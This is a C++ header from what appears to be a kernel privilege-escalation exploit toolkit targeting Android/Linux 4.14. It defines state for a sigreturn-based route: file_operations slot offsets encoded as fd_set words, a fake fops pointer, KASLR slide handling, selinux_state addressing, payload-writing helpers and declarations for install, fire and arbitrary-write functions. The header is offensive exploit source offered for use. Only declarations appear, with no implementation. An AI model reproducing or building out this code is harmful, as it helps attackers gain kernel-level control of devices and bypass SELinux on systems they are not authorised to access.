#ifndef LSPRIVILEGE_ROUTE_SIGRETURN_STATE_H
#define LSPRIVILEGE_ROUTE_SIGRETURN_STATE_H

#include <array>
#include <atomic>
#include <cstdint>
#include <cstring>
#include <sys/types.h>

#include "profile/model.h"
#include "memory/payload_builder.h"

namespace lsprivilege::route::sigreturn_stack {
    inline constexpr size_t kOverlayBytes = 0x200;

    /* 4.14 file_operations slots expressed as fd_set words. */
    inline constexpr int32_t kFopsWordLlseek = 1;
    inline constexpr int32_t kFopsWordRead = 2;
    inline constexpr int32_t kFopsWordWrite = 3;
    inline constexpr int32_t kFopsWordIoctl = 9;
    inline constexpr int32_t kFopsWordCompatIoctl = 10;
    inline constexpr int32_t kFopsWordMmap = 11;
    inline constexpr int32_t kFopsWordOpen = 12;
    inline constexpr int32_t kFopsWordRelease = 14;

    inline constexpr int32_t kHolderNfds = 320;
    inline constexpr int32_t kHolderWordsPerSet = 5;
    inline constexpr int32_t kHolderWords = 15;
    inline constexpr int32_t kHolderVoteMin = 3;
    inline constexpr int32_t kHolderCandidates = 256;

    struct ChannelState final {
        std::atomic<int32_t> holder_started{0};
        std::atomic<uintptr_t> holder_table{0};
        std::atomic<bool> layout_published{false};
        uintptr_t slide = 0;
        uintptr_t image_base = 0;
        bool use_select_primitive = false;
        uintptr_t bootid_data_addr = 0;
        uintptr_t select_fake_fops = 0;
        uintptr_t select_mm_hint = 0;
        pid_t select_helper_pid = -1;
        profile::SigreturnLayout layout{};
        int32_t channel_fd = -1;
        std::array<int32_t, 96> candidates{};
        int32_t candidate_count = 0;
        int32_t holder_block_fd = -1;
        std::array<char, 256> ashmem_path{};
        unsigned char overlay[kOverlayBytes]{};
    };

    /* Route-level singleton: the holder, the stack table and the channel
     * outlive one run() call and are released by finalize(). This is the
     * documented §2.4 route exception; no other mutable global is added. */
    ChannelState &state();

    /* Kernel-image data (selinux_state, ashmem_misc.fops, ...) is only
     * validly addressable through the KASLR image mapping on this build. */
    inline uintptr_t image_alias(uint64_t off) {
        return state().image_base + static_cast<uintptr_t>(off);
    }

    inline bool is_kernel_ptr(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    inline void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    inline void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    bool start_holder();
    void sigreturn_install();
    void sigreturn_fire();
    uintptr_t sigprobe_base();

    /* Non-perf app-context channel helpers (select_stack_write.cpp). */
    bool select_install_channel();
    bool select_apply_request(const memory::WriteRequest &request);
    void select_finalize_channel();
} // namespace lsprivilege::route::sigreturn_stack

#endif
